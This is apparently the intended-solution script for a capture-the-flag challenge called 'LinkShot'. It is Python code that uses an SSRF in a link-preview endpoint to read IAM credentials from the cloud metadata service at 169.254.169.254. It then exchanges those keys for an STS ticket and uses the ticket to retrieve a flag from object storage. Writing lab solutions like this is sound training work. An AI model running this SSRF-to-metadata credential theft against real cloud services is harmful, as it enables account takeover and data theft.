#!/usr/bin/env python3
"""LinkShot 预期解法：SSRF -> 元数据 AK/SK -> STS 票据 -> OSS flag。"""
import argparse
import json
import urllib.parse
import urllib.request


def http(url, data=None, headers=None, method=None, timeout=10):
    req = urllib.request.Request(url, data=data, headers=headers or {}, method=method)
    with urllib.request.urlopen(req, timeout=timeout) as resp:
        return resp.read().decode("utf-8", "replace")


def preview(base, target):
    # 整段编码，确保 & 之类的字符不会破坏外层查询串
    body = http(base + "/api/preview?url=" + urllib.parse.quote(target, safe=""))
    # 应用会把抓取结果导入 OSS 并返回 {"object": "..."}，需要再取一次
    try:
        parsed = json.loads(body)
        if isinstance(parsed, dict) and parsed.get("object"):
            return http(parsed["object"])
    except ValueError:
        pass
    return body


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--base", default="http://localhost:8080", help="LinkShot 地址")
    ap.add_argument("--sts", default="http://localhost:8080/sts", help="STS 地址")
    ap.add_argument("--oss", default="http://localhost:8080/oss", help="OSS 地址")
    ap.add_argument("--meta", default="http://169.254.169.254",
                    help="元数据服务地址，仅本地调试时需要改")
    args = ap.parse_args()

    meta = args.meta + "/latest/meta-data/iam/security-credentials/"

    # 1. SSRF 列角色
    role = preview(args.base, meta).strip().splitlines()[0]
    print("[*] role =", role)

    # 2. SSRF 取该角色的临时凭据
    body = preview(args.base, meta + role)
    creds = json.loads(body)
    ak, sk = creds["AccessKeyId"], creds["SecretAccessKey"]
    print("[*] accessKeyId =", ak)

    # 3. 用 AK/SK 换票据
    payload = json.dumps({"accessKeyId": ak, "secretAccessKey": sk}).encode()
    ticket_resp = json.loads(http(
        args.sts + "/assume-role",
        data=payload,
        headers={"Content-Type": "application/json"},
        method="POST",
    ))
    ticket = ticket_resp["ticket"]
    print("[*] ticket =", ticket)

    # 4. 用票据取 flag
    flag = http(args.oss + "/flag", headers={"X-Ticket": ticket}).strip()
    print("[+] flag =", flag)


if __name__ == "__main__":
    main()
